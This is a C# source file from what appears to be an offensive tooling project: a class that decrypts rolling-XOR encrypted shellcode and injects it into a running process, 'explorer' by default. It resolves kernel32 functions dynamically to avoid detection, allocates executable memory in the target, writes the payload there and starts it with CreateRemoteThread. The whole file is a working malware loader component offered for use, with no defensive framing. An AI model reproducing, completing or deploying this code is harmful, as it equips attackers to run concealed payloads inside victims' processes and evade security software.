using System;
using System.Runtime.InteropServices;
using System.Diagnostics;
using System.Text;
using System.Collections.Generic;

namespace Injection
{
    class ProgramKernel32 : IInjectionStrategy
    {
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr OpenProcessDelegate(uint processAccess, bool bInheritHandle, int processId);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr VirtualAllocExDelegate(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate bool WriteProcessMemoryDelegate(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, Int32 nSize, out IntPtr lpNumberOfBytesWritten);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate IntPtr CreateRemoteThreadDelegate(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

        // Constants commonly used with this function
        public const uint INFINITE = 0xFFFFFFFF;
        public const uint WAIT_OBJECT_0 = 0x00000000;
        public const uint WAIT_TIMEOUT = 0x00000102;
        public const uint WAIT_FAILED = 0xFFFFFFFF;
        
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate uint WaitForSingleObjectDelegate(IntPtr hHandle, uint dwMilliseconds);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        public delegate bool GetExitCodeThreadDelegate(IntPtr hThread, out uint lpExitCode);
        private byte[] payload;
        public void Inject<T, U>(EncryptedPayload<T,U> encryptedPayload)
        {
            Console.WriteLine("[*] Decrypting payload...");
            this.payload = CustomDecoder.DecryptRollingXORMultiSeed(encryptedPayload.shellcode, encryptedPayload.ivSeed);
            Console.WriteLine($"[+] Payload decrypted successfully. Length: {this.payload.Length} bytes.");

        }
        private string processName = "explorer";

        public void SetProcessName(string processName)
        {
            this.processName = processName;
        }

        public void SetDownloadUrl(string downloadUrl)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        public void SetPayloadName(string payloadName)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        public void SetPayloadType(string payloadType)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        public void SetPayloadReflectionString(string payloadReflectionString)
        {
            // This method is required by the IInjectionStrategy interface but is not used in this class.
        }
        public void run()
        {
            if (this.payload == null || this.payload.Length == 0)
            {
                Console.WriteLine("Error: Buffer is empty.");
                return;
            }

            Console.WriteLine("[*] Starting injection using kernel32.dll functions...");
            IntPtr pOpenProcess = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "OpenProcess");
            OpenProcessDelegate OpenProcess = (OpenProcessDelegate)Marshal.GetDelegateForFunctionPointer(pOpenProcess, typeof(OpenProcessDelegate));

            IntPtr pVirtualAllocEx = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "VirtualAllocEx");
            VirtualAllocExDelegate VirtualAllocEx = (VirtualAllocExDelegate)Marshal.GetDelegateForFunctionPointer(pVirtualAllocEx, typeof(VirtualAllocExDelegate));

            IntPtr pWriteProcessMemory = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "WriteProcessMemory");
            WriteProcessMemoryDelegate WriteProcessMemory = (WriteProcessMemoryDelegate)Marshal.GetDelegateForFunctionPointer(pWriteProcessMemory, typeof(WriteProcessMemoryDelegate));

            IntPtr pCreateRemoteThread = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "CreateRemoteThread");
            CreateRemoteThreadDelegate CreateRemoteThread = (CreateRemoteThreadDelegate)Marshal.GetDelegateForFunctionPointer(pCreateRemoteThread, typeof(CreateRemoteThreadDelegate));

            IntPtr pWaitForSingleObject = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "WaitForSingleObject");
            WaitForSingleObjectDelegate WaitForSingleObject = (WaitForSingleObjectDelegate)Marshal.GetDelegateForFunctionPointer(pWaitForSingleObject, typeof(WaitForSingleObjectDelegate));

            IntPtr pGetExitCodeThread = CoreDInvoke.GetNativeFunctionPointer("kernel32.dll", "GetExitCodeThread");
            GetExitCodeThreadDelegate GetExitCodeThread = (GetExitCodeThreadDelegate)Marshal.GetDelegateForFunctionPointer(pGetExitCodeThread, typeof(GetExitCodeThreadDelegate));

            Process[] processes = Process.GetProcessesByName(this.processName);
            if (processes.Length == 0)
            {
                Console.WriteLine($"{this.processName} process not found.");
                return;
            }
            IntPtr hProcess = OpenProcess(0x001F0FFF, false, processes[0].Id);
            
            IntPtr addr = VirtualAllocEx(hProcess, IntPtr.Zero, (uint)this.payload.Length, 0x3000, 0x40);        
            IntPtr outSize;
            if (!WriteProcessMemory(hProcess, addr, this.payload, this.payload.Length, out outSize))
            {
                Console.WriteLine("Error: Failed to write payload to process memory.");
                int errorCode = Marshal.GetLastWin32Error();
                Console.WriteLine("Payload length: " + (this.payload != null ? this.payload.Length.ToString() : "null"));
                Console.WriteLine("Out size: " + (outSize != IntPtr.Zero ? outSize.ToString() : "null"));
                Console.WriteLine($"WriteProcessMemory failed. Windows Error Code: {errorCode}.");
                return;
            }
            IntPtr hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0, addr, IntPtr.Zero, 0, IntPtr.Zero);
            if (hThread == IntPtr.Zero)
            {
                Console.WriteLine("Error: Failed to create remote thread.");
                return;
            }
            WaitForSingleObject(hThread, 10000); // Wait up to 10 seconds
            if (GetExitCodeThread(hThread, out uint exitCode))
            {
                // A standard successful sRDI execution loop usually exits with 0 or the DllMain return flag (1)
                if (exitCode == 0xC0000005) 
                {
                    Console.WriteLine("The shellcode crashed due to an Access Violation (0xC0000005).");
                }
                else 
                {
                    Console.WriteLine($"Injection thread completed. Exit Code: {exitCode}");
                }
            }            
        }            
    }
}
    


